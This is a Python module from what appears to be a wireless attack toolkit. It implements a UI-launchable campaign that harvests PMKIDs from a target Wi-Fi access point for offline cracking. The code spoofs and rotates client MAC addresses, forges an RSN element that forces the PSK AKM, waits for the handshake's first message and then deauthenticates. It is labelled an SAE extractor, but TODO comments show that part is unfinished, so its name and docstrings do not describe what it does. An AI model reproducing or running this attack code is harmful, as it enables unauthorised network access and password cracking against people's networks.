"""SAEnguine (MediaTek only) SAE commit extractor.
"""

from __future__ import annotations

import asyncio
import enum
import logging
import time
from typing import Optional

from wifit3.models import AccessPoint
from wifit3.dot11 import build_deauth, mac_to_str, str_to_mac
from wifit3.dot11.ie import force_psk_akm, GENERIC_RSN_IE
from wifit3.dot11.pmf import PmfPosture
from wifit3.dot11.rsn import AKM_PSK

from . import treelog
from .campaign import Campaign
from wifit3.wlan.array import WlanArray
from wifit3.wlan.interface import WlanInterface
from wifit3.wlan.station import Association

logger = logging.getLogger(__name__)


# TODO: SaePweFail?
class PmkidFail(enum.Enum):
    """Why a PMKID harvest failed."""
    PMF_REQUIRED = "pmf_required"   # AP only associates protected (802.11w) clients
    PMF_INVALID = "pmf_invalid"       # AP advertises contradictory MFPC/MFPR bits
    NO_PSK_AKM = "no_psk_akm"       # AP offers no PSK AKM to harvest (e.g. SAE-only)
    NO_KDE = "no_kde"               # M1 arrived but carried no PMKID KDE
    NO_RESPONSE = "no_response"     # never got an M1 (AP stayed silent)


# Only plain PSK: the active harvester forces AKM=PSK and stops at M1, so it yields the HMAC-SHA1
# PMKID alone. (FT-PSK/PSK-SHA256 PMKIDs also crack but need an M2; see crack.handshake.crackable_pmkid_akm.)
_HARVESTABLE_AKMS = (AKM_PSK,)


class SaeHarvestCampaign(Campaign):
    """Run a PMKID harvest against a single AP."""

    button_id = "btn-saenguine-pwe"
    key = "saenguine-pwe"
    stoppable = True
    idle_label = "SAEnguine PWE"
    run_label = "Stop SAENguine"
    idle_variant = "primary"
    run_variant = "error"

    @classmethod
    def visible(cls, ap) -> bool:
        """Shown when the AP's RSN element advertises a harvestable (PSK) AKM, OR when its
        encryption isn't confirmed yet. Hidden for WPA1: the PMKID is an RSN KDE."""
        # TODO: SAE and ap.chipset == "MediaTek"
        akms = set(ap.akm_suites)
        if set(_HARVESTABLE_AKMS) & akms and ap.rsn_valid:
            return True   # confirmed harvestable PSK
        if akms:
            return False  # confirmed AKM(s), none harvestable
        return ap.encryption in (None, "Unknown")  # unconfirmed → disabled

    @classmethod
    def ineligible_reason(cls, ap) -> Optional[str]:
        """None (enabled) once a PSK AKM is confirmed and the SSID is known."""
        if ap.is_hidden:
            return "hidden SSID: can't associate"
        if set(_HARVESTABLE_AKMS) & set(ap.akm_suites):
            return None
        return "encryption not confirmed yet (no beacon RSN)"

    def status_under_card(self) -> str:
        return "● SAEnguine"

    def status_headlines(self, vault) -> list[str]:
        # TODO: self.pmkid -> self.sae_commit?
        if self.pmkid:
            return [treelog.on_green("✓ SAEnguine PWE harvested"),
                    "[dim]saved to captures/[/dim]"]
        if self.fail_reason:
            return ["[bold red]● SAEnguine harvest failed[/bold red]",
                    f"[dim]{self.fail_reason.value}[/dim]"]
        if self.source_mac is None:
            return ["[bold cyan]● Harvesting SAEnguine PWE[/bold cyan]"]
        return ["[bold cyan]● Harvesting SAEnguine PWE[/bold cyan]",
                f"[dim]authenticating as {self.client_mac}[/dim]"]

    def __init__(self, array: WlanArray, ap: AccessPoint, *,
                 attempts: int = 3, m1_timeout: float = 2.0):
        # TODO: No attempts/timeout
        super().__init__(array, ap)
        self.bssid_bytes = str_to_mac(ap.bssid)
        self.source_mac: Optional[bytes] = None
        self.attempts = attempts
        self.m1_timeout = m1_timeout
        self.fail_reason: Optional[PmkidFail] = None
        self.pmkid: Optional[bytes] = None
        # The Assoc RSN IE (single AKM=PSK), rebuilt from the AP's ciphers.
        self._assoc_rsn_ie: bytes = GENERIC_RSN_IE

    @property
    def client_mac(self) -> str:
        """The forged STA MAC we currently impersonate."""
        return mac_to_str(self.source_mac)

    # ---- Driver -------------------------------------------------------------

    def _received_m1(self):
        # TODO: _received_commit (?)
        """The parser-created Handshake for our forged MAC on this AP once M1 lands."""
        ap_state = self.array.access_points.get(self.ap.bssid.lower())
        if not ap_state:
            return None
        return ap_state.handshakes.get(mac_to_str(self.source_mac))

    async def _send_leaving_deauth(self, iface: WlanInterface, count: int = 3) -> None:
        """Deauth the AP (×count) the instant we have M1 (we're done)."""
        frame = build_deauth(self.bssid_bytes, self.source_mac, self.bssid_bytes, 3)
        for _ in range(count):
            await iface.send_no_wait(frame)
            await asyncio.sleep(0.003)

    async def _loop(self) -> None:
        """Try up to ``self.attempts`` association rounds."""
        self.fail_reason = None

        # TODO: No PMF restrictions
        posture = self.ap.pmf_posture
        if posture is PmfPosture.REQUIRED:
            self.fail_reason = PmkidFail.PMF_REQUIRED
        elif posture is PmfPosture.INVALID:
            self.fail_reason = PmkidFail.PMF_INVALID
        if self.fail_reason is not None:
            logger.info("[PMKID] %s has %s PMF, skipping.", self.ap.bssid, posture)
            return

        # TODO: Try H&P first, fallback to H2E.
        # Force a single AKM = PSK in our Assoc IE
        akm = next((a for a in _HARVESTABLE_AKMS
                    if a in (self.ap.akm_suites or ())), None)
        if akm is None:
            self.fail_reason = PmkidFail.NO_PSK_AKM
            logger.info("[PMKID] %s offers no PSK AKM (akm_suites=%s), can't harvest.",
                        self.ap.bssid, self.ap.akm_suites)
            return
        # The generic is a valid RSN IE
        base_rsn = self.ap.rsn_ie or GENERIC_RSN_IE
        self._assoc_rsn_ie = (
            force_psk_akm(base_rsn, akm, pmf_capable=self.ap.pmf_capable) or GENERIC_RSN_IE
        )
        logger.info("[PMKID] forged Assoc RSN IE (AKM→PSK 0x%02x, mfp_capable=%s): %s",
                    akm, self.ap.pmf_capable, self._assoc_rsn_ie.hex())

        lease = self.array.lease(channel=self.ap.channel, bssid=self.bssid_bytes)
        async with lease as iface:
            self.source_mac = lease.active_monitor_mac
            for attempt in range(1, self.attempts + 1):
                if self.stopped:
                    return
                if attempt > 1:
                    self.source_mac = await lease.set_random_mac()
                logger.info(
                    f"[PMKID] Attempt {attempt}/{self.attempts}: Auth + Assoc Req to "
                    f"{self.ap.bssid} as {mac_to_str(self.source_mac)}"
                )
                self.log(treelog.branch(f"Auth → Assoc [dim bold](client: {self.client_mac})[/dim bold]"
                                        + (f" [dim](retry {attempt})[/dim]" if attempt > 1 else "")))
                # TODO: Don't use Association; construct the SAE H&P (or H2E) auth request bytes here
                assoc = Association(iface, self.ap.bssid, self.ap.ssid_bytes or b"",
                                    self.ap, our_mac=self.source_mac,
                                    assoc_trailer_ies=self._assoc_rsn_ie,
                                    should_stop=lambda: self.stopped,
                                    beacon_frame=self.ap.last_beacon_frame)
                assoc.start()
                try:
                    await assoc.associate()
                finally:
                    assoc.stop()

                # Poll the parser-populated handshake dict for our forged MAC's M1.
                deadline = time.time() + self.m1_timeout
                while time.time() < deadline:
                    if self.stopped:
                        return
                    hs = self._received_m1()  # _received_h2e_commit
                    if hs is not None:
                        await self._send_leaving_deauth(iface)
                        await asyncio.sleep(0.5)
                        if hs.pmkid:
                            if hs.pmkid_akm is None:
                                hs.pmkid_akm = AKM_PSK    # we negotiated PSK in our Assoc
                            logger.info(
                                f"[PMKID] Harvested {hs.pmkid.hex()} from {self.ap.bssid} "
                                f"(STA {mac_to_str(self.source_mac)})"
                            )
                            self.log(treelog.branch("[bold]M1[/bold] received: "
                                                    "[bright_green]PMKID present[/bright_green]"))
                            self.pmkid = hs.pmkid
                            return
                        self.fail_reason = PmkidFail.NO_KDE
                        logger.info(
                            f"[PMKID] {self.ap.bssid} answered with a PMKID-less M1: "
                            f"this AP doesn't expose one; not retrying."
                        )
                        return
                    await asyncio.sleep(0.05)

                logger.info(
                    f"[PMKID] Attempt {attempt}: no M1 (AP silent), rotating MAC and retrying."
                )
                if attempt < self.attempts:
                    self.log(treelog.branch(treelog.on_orange("M1 not received")
                                            + " [dim](AP silent, retrying…)[/dim]"))

        self.fail_reason = PmkidFail.NO_RESPONSE
